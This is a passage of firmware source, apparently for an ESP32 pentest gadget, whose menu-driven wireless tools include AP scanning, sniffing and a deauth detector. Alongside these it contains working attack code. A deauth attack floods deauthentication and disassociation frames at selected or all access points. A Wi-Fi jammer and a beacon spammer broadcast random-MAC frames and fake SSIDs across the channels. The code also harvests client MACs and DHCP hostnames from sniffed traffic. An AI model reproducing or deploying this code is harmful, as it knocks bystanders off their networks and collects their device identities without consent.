      if (r >= 5) break;
      char line[24];
      if (r < BS_OPT_COUNT) {
        snprintf(line, sizeof(line), "%u networks",
                 (unsigned)BS_OPTIONS[r]);
      } else {
        strcpy(line, ">> Infinite Random");
      }
      drawRow(11 + (int16_t)r * 9, line, r == wtSel);
    }
    printFooter("A/B  #start  *exit");
    return;
  }

  drawHeader("BEACON SPAM");

  char big[16];
  snprintf(big, sizeof(big), "%lu", (unsigned long)bsSent);
  printCentered(big, 11, 2);

  char line[28];
  if (bsInfinite) {
    snprintf(line, sizeof(line), "Infinite: ON  Nets:%lu",
             (unsigned long)bsInfiniteNets);
    display.setCursor(0, 29); display.print(line);
    snprintf(line, sizeof(line), "SSID %.16s", bsCurSsid);
    display.setCursor(0, 40); display.print(line);
    printFooter("1=inf #stop *exit");
  } else {
    snprintf(line, sizeof(line), "Fake nets: %u",
             (unsigned)bsActive);
    display.setCursor(0, 30); display.print(line);
    snprintf(line, sizeof(line), "Channel: %u",
             (unsigned)bsChannel);
    display.setCursor(0, 41); display.print(line);
    printFooter("# stop  *exit");
  }
}

// ---------------------------------------------------------------------------
// Tool start / stop plumbing
// ---------------------------------------------------------------------------
void resetWirelessCounters() {
  cntMgmt = 0; cntData = 0; cntCtrl = 0;
  cntDeauth = 0; cntDisassoc = 0;
  deauthAlarm = 0; lastAlarmMs = 0;
  memset(lastDeauthBssid, 0, 6);
  lastDeauthChannel = 0; lastDeauthReason = 0;

  ppsLastMgmt = 0; ppsLastData = 0; ppsLastCtrl = 0;
  pktPps = 0; ppsMgmt = 0; ppsData = 0; ppsCtrl = 0;
  ppsStartMs = millis();

  radarRssi = -127; radarMin = -127; radarMax = -127; radarFrames = 0;

  atkSent = 0; atkErrors = 0; atkRoundRobin = 0; atkLastTx = 0;
  atkAll = false; atkMask = 0;

  jamSent = 0; jamErrors = 0; jamLastTx = 0; jamStartMs = 0;
  jamFps = 0; jamFpsFrames = 0; jamFpsTick = 0;

  bsSent = 0; bsIndex = 0; bsInfinite = 0; bsInfiniteNets = 0;
  bsCurSsid[0] = '\0';

  bleSent = 0; bleCycles = 0; bleLastCycle = 0; bleStartMs = 0;
  bleErrors = 0;
#ifdef WT_RAW_SELFTEST
  bleRotGaps = 0; bleRotSumMs = 0;
  bleRotMinMs = 0xFFFFFFFFu; bleRotMaxMs = 0;
#endif

  sniffClear();
}

void enterWifiMenu() {
  stopReceiver();
  ELECHOUSE_cc1101.setSidle();
  wirelessRadioOff();

  wtMenuIndex = 0;
  wtMenuTop = 0;
  wifiDigitNav.lastDigit = 0;
  wifiDigitNav.lastMs = 0;
  setMode(MODE_WIFI_MENU);
  Serial.println("WiFi tools menu");
}

void runWirelessTool(uint8_t tool) {
  if (tool >= WT_COUNT) return;

  wirelessRadioOff();

  wtTool = tool;
  wtPhase = 0;
  wtSel = 0;
  wtTop = 0;
  bleSpamTop = 0;
  apCount = 0;
  scanRunning = false;
  scanDoneMs = 0;
  wtScanSetup = wtToolHasScanChooser(tool);
  wtScanChoice = 0;
  wtAutoFast = false;
  wtAutoPollTicks = 0;
  wtAutoScanStarts = 0;
  wtScanNextMs = 0;
  deauthAll = false;
  deauthSelMask = 0;
  atkAll = false;
  atkMask = 0;
  resetWirelessCounters();

  wtRngState = (uint32_t)millis() ^ 0xA5A5A5A5u;
  if (wtRngState == 0) wtRngState = 0x13579BDFu;

  Serial.print("Wireless tool: ");
  Serial.println(WT_NAMES[tool]);

  switch (tool) {
    case WT_AP_SCAN:
    case WT_RSSI_RADAR:
    case WT_WIFI_CLIENTS:
      if (!wtScanSetup) {
        wifiStartScan();
      }
      break;

    case WT_DEAUTH_ATTACK:
      wifiStartScan();
      break;

    case WT_CHANNEL_ANALYZER:
      wtChanPurpose = 0;
      wtChanCursor = 0;
      break;                     // phase 0 = channel checkboxes

    case WT_JAMMER:
      wtChanPurpose = 1;
      wtChanCursor = 0;
      break;                     // phase 0 = channel checkboxes

    case WT_HIDDEN_SSID:
      if (wifiStartSniff(SNIFF_HIDDEN, WIFI_PROMIS_FILTER_MASK_MGMT))
        wifiSetChannel(1);
      break;

    case WT_PROBE_SNIFFER:
      if (wifiStartSniff(SNIFF_PROBE, WIFI_PROMIS_FILTER_MASK_MGMT))
        wifiSetChannel(1);
      break;

    case WT_PACKET_MONITOR:
      pktChannel = 1;
      if (wifiStartSniff(SNIFF_PACKET, PROMIS_TRAFFIC)) wifiSetChannel(1);
      break;

    case WT_DEAUTH_DETECTOR:
      if (wifiStartSniff(SNIFF_DEAUTH, WIFI_PROMIS_FILTER_MASK_MGMT))
        wifiSetChannel(1);
      break;

    case WT_BEACON_SPAM:
      wifiStart();
      wifiSetChannel(1);
      break;

    case WT_BLE_JAMMER:
    case WT_BLE_SPAM:
      break;      // BLE starts on '#' on the setup screen

    case WT_BLE_DETECTOR:   bleDetectorStart();  break;
    case WT_BLE_SCANNER:    bleScannerStart();   break;
    case WT_BLE_TRACKER:    bleTrackerStart();   break;
    case WT_BLE_VENDOR:     bleVendorStart();    break;
    case WT_BLE_GATT:       bleGattStart();      break;
    case WT_BLE_BEACON:     bleBeaconStart();    break;
    default: break;
  }

  wtUiTick = millis();
  wtHopTick = millis();
  setMode(MODE_WIRELESS_TOOL);
}

void wirelessExitToolToMenu() {
  wirelessRadioOff();
  setMode((wtTool < WT_BLE_JAMMER) ? MODE_WIFI_MENU : MODE_BLE_MENU);
  uiDirty = true;
}

void radarStartOn(uint8_t index) {
  if (index >= apCount) return;

  esp_wifi_set_promiscuous(false);
  sniffKind = SNIFF_NONE;

  memcpy(radarBssid, apList[index].bssid, 6);
  copyText(radarSsid, sizeof(radarSsid), apList[index].ssid);
  radarChannel = apList[index].channel;
  radarRssi = -127; radarMin = -127; radarMax = -127; radarFrames = 0;

  if (!wifiStartSniff(SNIFF_RADAR, WIFI_PROMIS_FILTER_MASK_MGMT)) return;
  wifiSetChannel(radarChannel);

  wtPhase = 1;
  uiDirty = true;
}

void deauthAttackStart() {
  if (apCount == 0) {
    wifiStartScan();
    return;
  }

  uint32_t valid = (apCount >= 32) ? 0xFFFFFFFFu : ((1u << apCount) - 1u);
  uint32_t mask = deauthAll ? valid : (deauthSelMask & valid);
  if (mask == 0) return;

  atkAll = deauthAll;
  atkMask = mask;
  atkSent = 0; atkErrors = 0; atkRoundRobin = 0; atkLastTx = 0;

  if (!wifiStart()) return;
  esp_wifi_set_promiscuous(false);
  sniffKind = SNIFF_NONE;
  wifiSetChannel(1);

  wtPhase = 1;
  uiDirty = true;
#ifdef WT_RAW_SELFTEST
  Serial.printf("DEAUTH attack start: all=%d mask=0x%06lX aps=%u\n",
                (int)atkAll, (unsigned long)atkMask, (unsigned)apCount);
#endif
}

void jammerStart() {
  if (!wifiStart()) return;

  esp_wifi_set_promiscuous(false);
  sniffKind = SNIFF_NONE;

  jamChoice = 0;                       // hop across the checked channels
  jamChannel = chanMaskNext(1);
  jamSent = 0; jamErrors = 0; jamLastTx = 0;
  jamStartMs = millis();
  jamFps = 0; jamFpsFrames = 0; jamFpsTick = jamStartMs;
  wifiSetChannel(jamChannel);

  wtPhase = 1;
  uiDirty = true;
}

void beaconSpamStart() {
  if (!wifiStart()) return;

  esp_wifi_set_promiscuous(false);
  sniffKind = SNIFF_NONE;

  bsOpt = wtSel;
  bsInfinite = (wtSel >= BS_OPT_COUNT) ? 1 : 0;
  bsInfiniteNets = 0;
  bsCurSsid[0] = '\0';

  if (!bsInfinite) beaconSpamBuildFinite();

  bsChannel = 1;
  bsSent = 0;
  bsIndex = 0;
  bsLastTx = 0;
  wifiSetChannel(bsChannel);

  wtPhase = 1;
  uiDirty = true;
}

// ---------------------------------------------------------------------------
// Key handlers for Wi-Fi tools
// ---------------------------------------------------------------------------
void handleApScanKey(char key) {
  if (key == 'A') {
    if (wtSel > 0) wtSel--;
    uiDirty = true;
  } else if (key == 'B') {
    if (apCount > 0 && wtSel + 1 < apCount) wtSel++;
    uiDirty = true;
  } else if (key == '#') {
    wifiStartScan();
    uiDirty = true;
  }
}

void handleChannelAnalyzerKey(char key) {
  if (key == '#') {
    wifiStartScan();
    uiDirty = true;
  }
}

void handleRadarKey(char key) {
  if (wtPhase == 0) {
    if (key == 'A') {
      if (wtSel > 0) wtSel--;
      uiDirty = true;
    } else if (key == 'B') {
      if (apCount > 0 && wtSel + 1 < apCount) wtSel++;
      uiDirty = true;
    } else if (key == '#' && apCount > 0) {
      radarStartOn(wtSel);
    }
    return;
  }

  if (key == 'A' || key == 'B') {
    if (apCount > 0) {
      int index = (int)wtSel + ((key == 'A') ? -1 : 1);
      if (index < 0) index = (int)apCount - 1;
      if (index >= (int)apCount) index = 0;
      wtSel = (uint8_t)index;
      radarStartOn(wtSel);
    }
  } else if (key == '#') {
    esp_wifi_set_promiscuous(false);
    sniffKind = SNIFF_NONE;
    wtPhase = 0;
    wifiStartScan();
    uiDirty = true;
  }
}

void handleSniffListKey(char key) {
  if (key == 'A') {
    if (wtSel > 0) wtSel--;
    uiDirty = true;
  } else if (key == 'B') {
    if (sniffCount > 0 && wtSel + 1 < sniffCount) wtSel++;
    uiDirty = true;
  } else if (key == '#') {
    sniffClear();
    wtSel = 0; wtTop = 0;
    uiDirty = true;
  }
}

void handlePacketKey(char key) {
  if (key == '1') {
    pktChannel = (pktChannel <= 1) ? 13 : (uint8_t)(pktChannel - 1);
    wifiSetChannel(pktChannel);
    uiDirty = true;
  } else if (key == '2') {
    pktChannel = (pktChannel >= 13) ? 1 : (uint8_t)(pktChannel + 1);
    wifiSetChannel(pktChannel);
    uiDirty = true;
  } else if (key == '#') {
    cntMgmt = 0; cntData = 0; cntCtrl = 0;
    ppsLastMgmt = 0; ppsLastData = 0; ppsLastCtrl = 0;
    pktPps = 0; ppsMgmt = 0; ppsData = 0; ppsCtrl = 0;
    ppsStartMs = millis();
    uiDirty = true;
  }
}

void handleDeauthDetectorKey(char key) {
  if (key == '#') {
    cntDeauth = 0; cntDisassoc = 0;
    deauthAlarm = 0; lastAlarmMs = 0;
    memset(lastDeauthBssid, 0, 6);
    lastDeauthChannel = 0; lastDeauthReason = 0;
    uiDirty = true;
  }
}

void handleDeauthAttackKey(char key) {
  if (wtPhase == 0) {
    if (wtSel > apCount) wtSel = apCount;
    if (key == 'A') {
      if (wtSel > 0) wtSel--;
      uiDirty = true;
    } else if (key == 'B') {
      if (wtSel < apCount) wtSel++;
      uiDirty = true;
    } else if (key == 'C') {
      if (wtSel == 0) {
        deauthAll = !deauthAll;
      } else if (wtSel <= apCount) {
        uint32_t bit = (1u << (wtSel - 1));
        if (deauthAll) {
          uint32_t valid = (apCount >= 32) ? 0xFFFFFFFFu
                                           : ((1u << apCount) - 1u);
          deauthAll = false;
          deauthSelMask = valid ^ bit;
        } else {
          deauthSelMask ^= bit;
        }
      }
      uiDirty = true;
    } else if (key == '#') {
      deauthAttackStart();
    }
    return;
  }

  if (key == '#') {
    wtPhase = 0;
    esp_wifi_set_promiscuous(false);
    sniffKind = SNIFF_NONE;
    wifiStartScan();
    uiDirty = true;
  }
}

void handleJammerKey(char key) {
  if (wtPhase == 0) {
    if (key == 'A') {
      if (wtSel > 0) wtSel--;
      uiDirty = true;
    } else if (key == 'B') {
      if (wtSel < 13) wtSel++;
      uiDirty = true;
    } else if (key == '#') {
      jammerStart();
    }
    return;
  }

  if (key == '#') {
    wtPhase = 0;
    wifiSetChannel(1);
    uiDirty = true;
  }
}

void handleBeaconSpamKey(char key) {
  if (wtPhase == 0) {
    if (key == 'A') {
      if (wtSel > 0) wtSel--;
      uiDirty = true;
    } else if (key == 'B') {
      if (wtSel + 1 < BS_SEL_COUNT) wtSel++;
      uiDirty = true;
    } else if (key == '#') {
      beaconSpamStart();
    }
    return;
  }

  if (key == '1') {
    bsInfinite = bsInfinite ? 0 : 1;
    if (bsInfinite) {
      bsInfiniteNets = 0;
      bsCurSsid[0] = '\0';
    } else {
      if (bsOpt >= BS_OPT_COUNT) bsOpt = 0;
      beaconSpamBuildFinite();
    }
    uiDirty = true;
  } else if (key == '#') {
    wtPhase = 0;
    bsInfinite = 0;
    wifiSetChannel(1);
    uiDirty = true;
  }
}

void handleWirelessToolKey(char key) {
  if (key == '*') {
    if (wtTool == WT_BLE_SPAM && wtPhase == 0 && bleSpamOtherMenu) {
      bleSpamOtherMenu = false;
      uiDirty = true;
      return;
    }
    wirelessExitToolToMenu();
    return;
  }

  if (wtScanSetup) {
    handleScanModeKey(key);
    return;
  }

  switch (wtTool) {
    case WT_AP_SCAN:          handleApScanKey(key);          break;
    case WT_CHANNEL_ANALYZER:
      if (wtPhase == 0) handleChannelSelectKey(key);
      else handleChannelAnalyzerKey(key);
      break;
    case WT_RSSI_RADAR:       handleRadarKey(key);           break;
    case WT_HIDDEN_SSID:
    case WT_PROBE_SNIFFER:    handleSniffListKey(key);       break;
    case WT_PACKET_MONITOR:   handlePacketKey(key);          break;
    case WT_DEAUTH_DETECTOR:  handleDeauthDetectorKey(key);  break;
    case WT_DEAUTH_ATTACK:    handleDeauthAttackKey(key);    break;
    case WT_JAMMER:
      if (wtPhase == 0) handleChannelSelectKey(key);
      else handleJammerKey(key);
      break;
    case WT_BEACON_SPAM:      handleBeaconSpamKey(key);      break;
    case WT_WIFI_CLIENTS:     handleClientsKey(key);         break;
    case WT_BLE_JAMMER:       handleBleJammerKey(key);       break;
    case WT_BLE_SPAM:         handleBleSpamKey(key);         break;
    case WT_BLE_DETECTOR:     handleBleDetectorKey(key);     break;
    case WT_BLE_SCANNER:      handleBleScannerKey(key);      break;
    case WT_BLE_TRACKER:      handleBleTrackerKey(key);      break;
    case WT_BLE_VENDOR:       handleBleVendorKey(key);       break;
    case WT_BLE_GATT:         handleBleGattKey(key);         break;
    case WT_BLE_BEACON:       handleBleBeaconKey(key);       break;
    default: break;
  }
}

// ---------------------------------------------------------------------------
// Background services
// ---------------------------------------------------------------------------
void serviceApScan() {
  if (wtAutoFast) {
    serviceAutoFastScan();
    return;
  }
  if (scanRunning) {
    if (wifiPollScan()) uiDirty = true;
    return;
  }
  if (apCount > 0 && scanDoneMs != 0 &&
      (uint32_t)(millis() - scanDoneMs) > 10000) {
    wifiStartScan();
    uiDirty = true;
  }
}

void serviceChannelAnalyzer() {
  serviceApScan();
}

void serviceRadar() {
  if (wtPhase == 0) {
    serviceApScan();
    return;
  }

  int rssi = (int)radarRssi;
  if (rssi > -127) {
    if (radarMin <= -127 || rssi < radarMin) radarMin = (int16_t)rssi;
    if (radarMax <= -127 || rssi > radarMax) radarMax = (int16_t)rssi;
  }

  if ((uint32_t)(millis() - wtUiTick) >= 250) {
    wtUiTick = millis();
    uiDirty = true;
  }
}

void serviceSniffer() {
  if ((uint32_t)(millis() - wtHopTick) >= 300) {
    wtHopTick = millis();
    wifiHopChannel();
  }
  if ((uint32_t)(millis() - wtUiTick) >= 500) {
    wtUiTick = millis();
    uiDirty = true;
  }
}

void servicePacket() {
  uint32_t now = millis();
  uint32_t dt = (uint32_t)(now - ppsStartMs);
  if (dt < 250) return;               // 4 refreshes per second, never blocks

  uint32_t m = cntMgmt, d = cntData, c = cntCtrl;
  uint32_t dm = (m >= ppsLastMgmt) ? (m - ppsLastMgmt) : m;
  uint32_t dd = (d >= ppsLastData) ? (d - ppsLastData) : d;
  uint32_t dc = (c >= ppsLastCtrl) ? (c - ppsLastCtrl) : c;

  ppsMgmt = (uint16_t)((dm * 1000u) / dt);   // rescaled to packets / second
  ppsData = (uint16_t)((dd * 1000u) / dt);
  ppsCtrl = (uint16_t)((dc * 1000u) / dt);
  pktPps = (uint16_t)(ppsMgmt + ppsData + ppsCtrl);

  ppsLastMgmt = m; ppsLastData = d; ppsLastCtrl = c;
  ppsStartMs = now;
}

void serviceDeauth() {
  if (deauthAlarm) {
    deauthAlarm = 0;
    lastAlarmMs = millis();
    uiDirty = true;
  }
  if ((uint32_t)(millis() - wtHopTick) >= 250) {
    wtHopTick = millis();
    wifiHopChannel();
  }
  if ((uint32_t)(millis() - wtUiTick) >= 500) {
    wtUiTick = millis();
    uiDirty = true;
  }
}

void serviceDeauthAttack() {
  if (wtPhase == 0) {
    if (scanRunning) {
      if (wifiPollScan()) uiDirty = true;
    } else if (apCount == 0 && scanDoneMs != 0 &&
               (uint32_t)(millis() - scanDoneMs) > 5000) {
      wifiStartScan();
    }
    return;
  }

  uint32_t now = millis();
  if ((uint32_t)(now - atkLastTx) < 12) return;
  atkLastTx = now;

  if (apCount == 0) {
    wtPhase = 0;
    uiDirty = true;
    return;
  }

  uint8_t selected[AP_MAX];
  uint8_t selectedCount = 0;
  for (uint8_t i = 0; i < apCount; i++) {
    if (atkAll || (atkMask & (1u << i))) {
      selected[selectedCount++] = i;
    }
  }
  if (selectedCount == 0) {
    wtPhase = 0;
    uiDirty = true;
    return;
  }

  for (uint8_t n = 0; n < 4; n++) {
    uint8_t index = selected[atkRoundRobin % selectedCount];
    atkRoundRobin++;

    if ((atkSent & 1) == 0) sendDeauthFrame(apList[index].bssid,
                                           apList[index].channel);
    else sendDisassocFrame(apList[index].bssid, apList[index].channel);
  }

  if (((atkSent + atkErrors) & 0x0F) == 0) uiDirty = true;
}

void serviceJammer() {
  if (wtPhase != 1) return;

  uint32_t now = millis();
  if (jamStartMs == 0) {
    jamStartMs = now;
    jamFpsTick = now;
    jamFpsFrames = 0;
  }
  if ((uint32_t)(now - jamLastTx) < 1) return;
  jamLastTx = now;

  if (jamChoice == 0) {
    if ((uint32_t)(now - wtHopTick) >= 70) {
      wtHopTick = now;
      jamChannel = chanMaskNext(jamChannel);
      wifiSetChannel(jamChannel);
    }
  } else {
    jamChannel = jamChoice;
  }

  uint8_t burst = 0;
  while (burst < 8) {
    uint8_t mac[6];
    randomMac(mac);

    uint8_t kind = (uint8_t)(wtRandom() % 10);
    int len = 0;

    if (kind < 2) {
      len = buildMgmtBroadcast(wtFrame, mac, 0xC0,
                               (uint16_t)(1 + (wtRandom() % 6)));
    } else if (kind < 4) {
      len = buildMgmtBroadcast(wtFrame, mac, 0xA0,
                               (uint16_t)(1 + (wtRandom() % 6)));
    } else {
      char ssid[17];
      snprintf(ssid, sizeof(ssid), "J%08lX", (unsigned long)wtRandom());
      len = buildBeaconFrame(ssid, mac, jamChannel);
    }

    if (sendRawFrame(wtFrame, len) != ESP_OK) {
      if (burst == 0) jamErrors++;
      break;
    }
    jamSent++;
    jamFpsFrames++;
    burst++;
  }

  if ((uint32_t)(now - jamFpsTick) >= 1000) {
    jamFps = (uint16_t)jamFpsFrames;
    jamFpsFrames = 0;
    jamFpsTick = now;
    uiDirty = true;
  } else if ((uint32_t)(now - wtUiTick) >= 250) {
    wtUiTick = now;
    uiDirty = true;
  }
}

void serviceBeaconSpam() {
  if (wtPhase != 1) return;

  uint32_t now = millis();
  if ((uint32_t)(now - bsLastTx) < 3) return;
  bsLastTx = now;

  if ((uint32_t)(now - wtHopTick) >= 100) {
    wtHopTick = now;
    bsChannel = (bsChannel >= 13) ? 1 : (uint8_t)(bsChannel + 1);
    wifiSetChannel(bsChannel);
  }

  if (bsInfinite) {
    char ssid[17];
    makeRandomSsid(ssid, sizeof(ssid));
    uint8_t mac[6];
    randomMac(mac);
    int len = buildBeaconFrame(ssid, mac, bsChannel);
    if (sendRawFrame(wtFrame, len) == ESP_OK) {
      bsSent++;
      bsInfiniteNets++;
      copyText(bsCurSsid, sizeof(bsCurSsid), ssid);
    }
  } else {
    if (bsActive == 0) return;
    uint8_t index = (uint8_t)(bsIndex % bsActive);
    int len = buildBeaconFrame(bsSsid[index], bsMac[index], bsChannel);
    if (sendRawFrame(wtFrame, len) == ESP_OK) bsSent++;
    bsIndex = (uint8_t)((bsIndex + 1) % bsActive);
  }

  if ((uint32_t)(now - wtUiTick) >= 150) {
    wtUiTick = now;
    uiDirty = true;
  }
}

void serviceWireless() {
  if (mode != MODE_WIRELESS_TOOL) return;
  if (wtScanSetup) return;

  switch (wtTool) {
    case WT_AP_SCAN:          serviceApScan();          break;
    case WT_CHANNEL_ANALYZER:
      if (wtPhase == 1) serviceChannelAnalyzer();
      break;
    case WT_RSSI_RADAR:       serviceRadar();           break;
    case WT_HIDDEN_SSID:
    case WT_PROBE_SNIFFER:    serviceSniffer();         break;
    case WT_PACKET_MONITOR:   servicePacket();          break;
    case WT_DEAUTH_DETECTOR:  serviceDeauth();          break;
    case WT_DEAUTH_ATTACK:    serviceDeauthAttack();    break;
    case WT_JAMMER:           serviceJammer();          break;
    case WT_BEACON_SPAM:      serviceBeaconSpam();      break;
    case WT_WIFI_CLIENTS:
      if (wtPhase == 0) serviceApScan();
      else if (wtPhase == 2) serviceClientsTx();
      else serviceClients();
      break;
    case WT_BLE_JAMMER:       serviceBleJammer();       break;
    case WT_BLE_SPAM:         serviceBleSpam();         break;
    case WT_BLE_DETECTOR:     serviceBleDetector();     break;
    case WT_BLE_SCANNER:      serviceBleScanner();      break;
    case WT_BLE_TRACKER:      serviceBleTracker();      break;
    case WT_BLE_VENDOR:       serviceBleVendor();       break;
    case WT_BLE_GATT:         serviceBleGatt();         break;
    case WT_BLE_BEACON:       if (wtPhase == 1) serviceBleBeacon(); break;
    default: break;
  }
}

// ---------------------------------------------------------------------------
// Tool screen dispatcher
// ---------------------------------------------------------------------------
void drawWirelessToolScreen() {
  if (wtScanSetup) {
    drawScanModeScreen();
    return;
  }
  switch (wtTool) {
    case WT_AP_SCAN:          drawApScanScreen();           break;
    case WT_CHANNEL_ANALYZER:
      if (wtPhase == 0) drawChannelSelectScreen();
      else drawChannelAnalyzerScreen();
      break;
    case WT_RSSI_RADAR:       drawRadarScreen();            break;
    case WT_HIDDEN_SSID:      drawHiddenScreen();           break;
    case WT_PROBE_SNIFFER:    drawProbeScreen();            break;
    case WT_PACKET_MONITOR:   drawPacketScreen();           break;
    case WT_DEAUTH_DETECTOR:  drawDeauthDetectorScreen();   break;
    case WT_DEAUTH_ATTACK:    drawDeauthAttackScreen();     break;
    case WT_JAMMER:
      if (wtPhase == 0) drawChannelSelectScreen();
      else drawJammerScreen();
      break;
    case WT_BEACON_SPAM:      drawBeaconSpamScreen();       break;
    case WT_WIFI_CLIENTS:     drawClientsScreen();          break;
    case WT_BLE_JAMMER:       drawBleJammerScreen();        break;
    case WT_BLE_SPAM:         drawBleSpamScreen();          break;
    case WT_BLE_DETECTOR:     drawBleDetectorScreen();      break;
    case WT_BLE_SCANNER:      drawBleScannerScreen();       break;
    case WT_BLE_TRACKER:      drawBleTrackerScreen();       break;
    case WT_BLE_VENDOR:       drawBleVendorScreen();        break;
    case WT_BLE_GATT:         drawBleGattScreen();          break;
    case WT_BLE_BEACON:       drawBleBeaconScreen();        break;
    default:                  drawHomeScreen();            break;
  }
}

// ===========================================================================
// Channel multi-select ([x] CH 1..13) for Channel Analyzer and Jammer
// ===========================================================================
bool chanMaskHas(uint8_t channel) {
  if (channel < 1 || channel > 13) return false;
  return (wtChanMask & (uint16_t)(1u << (channel - 1))) != 0;
}

uint8_t chanMaskCount() {
  uint8_t n = 0;
  for (uint8_t c = 1; c <= 13; c++) if (chanMaskHas(c)) n++;
  return n;
}

uint8_t chanMaskNext(uint8_t from) {
  for (uint8_t i = 1; i <= 13; i++) {
    uint8_t c = (uint8_t)(((from - 1 + i) % 13) + 1);
    if (chanMaskHas(c)) return c;
  }
  return 1;
}

void drawChannelSelectScreen() {
  beginFrame();
  drawHeader(wtChanPurpose == 0 ? "CHANNELS: SELECT"
                                : "JAMMER: SELECT");

  listWindow(13, wtChanCursor, 5, &wtTop);
  for (uint8_t r = 0; r < 5; r++) {
    uint8_t index = (uint8_t)(wtTop + r);
    if (index >= 13) break;
    uint8_t ch = (uint8_t)(index + 1);
    char line[20];
    snprintf(line, sizeof(line), "[%c] CH %u", chanMaskHas(ch) ? 'x' : ' ', ch);
    drawRow(11 + (int16_t)r * 9, line, index == wtChanCursor);
  }

  char footer[28];
  snprintf(footer, sizeof(footer), "C tick #run *out");
  printFooter(footer);
}

void handleChannelSelectKey(char key) {
  if (key == 'A') {
    wtChanCursor = (wtChanCursor == 0) ? 12 : (uint8_t)(wtChanCursor - 1);
    uiDirty = true;
    return;
  }
  if (key == 'B') {
    wtChanCursor = (uint8_t)((wtChanCursor + 1) % 13);
    uiDirty = true;
    return;
  }
  if (key == 'C' || key == '#') {
    uint8_t ch = (uint8_t)(wtChanCursor + 1);
    if (key == 'C') {
      wtChanMask ^= (uint16_t)(1u << (ch - 1));
      if (wtChanMask == 0) wtChanMask = (uint16_t)(1u << (ch - 1));
      uiDirty = true;
      return;
    }
    if (chanMaskCount() == 0) return;
    if (wtChanPurpose == 0) {
      wifiStartScan();
      wtPhase = 1;
    } else {
      jammerStart();
    }
    wifiDigitNav.lastDigit = 0;
    uiDirty = true;
    return;
  }
  if (digitNavEvent(key, 13, &wtChanCursor, &wifiDigitNav, millis())) {
    uint8_t ch = (uint8_t)(wtChanCursor + 1);
    wtChanMask ^= (uint16_t)(1u << (ch - 1));
    if (wtChanMask == 0) wtChanMask = (uint16_t)(1u << (ch - 1));
    uiDirty = true;
  }
}

// ===========================================================================
// WiFi Clients: passive MAC collection for one BSSID, names, checkboxes
// ===========================================================================
struct OuiEntry {
  uint8_t oui[3];
  const char* brand;
};

static const OuiEntry OUI_TABLE[] = {
  {{0x00,0x03,0x93}, "Apple"},   {{0x00,0x17,0xF2}, "Apple"},
  {{0x3C,0x15,0xC2}, "Apple"},   {{0xA4,0x83,0xE7}, "Apple"},
  {{0xF0,0x18,0x98}, "Apple"},   {{0x00,0x12,0xFB}, "Samsung"},
  {{0x34,0x23,0x87}, "Samsung"}, {{0x5C,0x0A,0x5B}, "Samsung"},
  {{0x8C,0x77,0x12}, "Samsung"}, {{0x28,0x6C,0x07}, "Xiaomi"},
  {{0x64,0x09,0x80}, "Xiaomi"},  {{0x78,0x11,0xDC}, "Xiaomi"},
  {{0x00,0x18,0x82}, "Huawei"},  {{0x48,0x46,0xFB}, "Huawei"},
  {{0x70,0x72,0x3C}, "Huawei"},  {{0x00,0x1B,0x21}, "Intel"},
  {{0x34,0x13,0xE8}, "Intel"},   {{0x5C,0x51,0x4F}, "Intel"},
  {{0x24,0x0A,0xC4}, "Espressif"}, {{0x24,0x6F,0x28}, "Espressif"},
  {{0x30,0xAE,0xA4}, "Espressif"}, {{0x84,0xF3,0xEB}, "Espressif"},
  {{0x00,0x1A,0x80}, "Sony"},    {{0x00,0x24,0xBE}, "Sony"},
  {{0x3C,0xCD,0x5D}, "Honor"},   {{0x00,0x1A,0x11}, "Google"},
  {{0x94,0xEB,0x2C}, "Google"},  {{0x00,0x12,0x5A}, "Microsoft"},
  {{0x28,0x18,0x78}, "Microsoft"}, {{0x00,0x1D,0x0F}, "TP-Link"},
  {{0x50,0xC7,0xBF}, "TP-Link"}, {{0x00,0x14,0x6C}, "Netgear"},
  {{0x20,0x4E,0x7F}, "Netgear"}, {{0x00,0x03,0x7F}, "Qualcomm"},
  {{0x00,0x19,0x9D}, "Nordic"},  {{0xB8,0x27,0xEB}, "Raspberry"}
};
constexpr uint8_t OUI_COUNT =
    (uint8_t)(sizeof(OUI_TABLE) / sizeof(OUI_TABLE[0]));

const char* ouiVendor(const uint8_t* mac) {
  for (uint8_t i = 0; i < OUI_COUNT; i++) {
    if (memcmp(mac, OUI_TABLE[i].oui, 3) == 0) return OUI_TABLE[i].brand;
  }
  return nullptr;
}

void clientsReset() {
  portENTER_CRITICAL(&clientMux);
  clientCount = 0;
  clientSelMask = 0;
  clientAll = false;
  memset(clientList, 0, sizeof(clientList));
  portEXIT_CRITICAL(&clientMux);
  clientsSent = 0;
  clientsErrors = 0;
  clientsLastTx = 0;
}

// Add / refresh one client MAC.
void clientTouch(const uint8_t* mac, int8_t rssi, const char* name) {
  if (mac == nullptr) return;
  if (mac[0] & 0x01) return;                       // multicast / broadcast
  if (memcmp(mac, clientsBssid, 6) == 0) return;

  portENTER_CRITICAL(&clientMux);
  int found = -1;
  for (uint8_t i = 0; i < clientCount; i++) {
    if (memcmp(clientList[i].mac, mac, 6) == 0) { found = (int)i; break; }
  }
  if (found < 0 && clientCount < CLIENT_MAX) {
    found = (int)clientCount;
    clientList[found].used = 1;
    memcpy(clientList[found].mac, mac, 6);
    clientList[found].name[0] = '\0';
    const char* brand = ouiVendor(mac);
    if (brand != nullptr) copyText(clientList[found].vendor,
                                   sizeof(clientList[found].vendor), brand);
    else clientList[found].vendor[0] = '\0';
    clientCount++;
  }
  if (found >= 0) {
    clientList[found].rssi = rssi;
    if (name != nullptr && name[0] != '\0') {
      copyText(clientList[found].name, sizeof(clientList[found].name), name);
    }
  }
  portEXIT_CRITICAL(&clientMux);
}

// Extract a DHCP hostname (option 12) or NetBIOS name from a data frame.
void clientParseNames(const uint8_t* p, int len, uint8_t subtype) {
  int qos = (subtype & 0x80) ? 2 : 0;
  int llc = 24 + qos;
  if (len < llc + 8 + 20) return;
  if (!(p[llc] == 0xAA && p[llc + 1] == 0xAA && p[llc + 2] == 0x03)) return;

  int ip = llc + 8;
  if (p[ip] >> 4 != 4 || p[ip + 9] != 17) return;    // IPv4 + UDP
  int udp = ip + 20;
  if (udp + 8 > len) return;
  uint16_t sport = (uint16_t)((p[udp] << 8) | p[udp + 1]);
  uint16_t dport = (uint16_t)((p[udp + 2] << 8) | p[udp + 3]);
  int pay = udp + 8;
  if ((sport == 67 || sport == 68 || dport == 67 || dport == 68) &&
      len >= pay + 240) {
    int o = pay + 240;                                // DHCP options
    while (o + 1 < len) {
      uint8_t opt = p[o];
      if (opt == 0) { o++; continue; }
      if (opt == 255) break;
      uint8_t olen = p[o + 1];
      if (o + 2 + olen > len) break;
      if (opt == 12 && olen > 0 && olen < 20) {
        char name[20];
        memcpy(name, p + o + 2, olen);
        name[olen] = '\0';
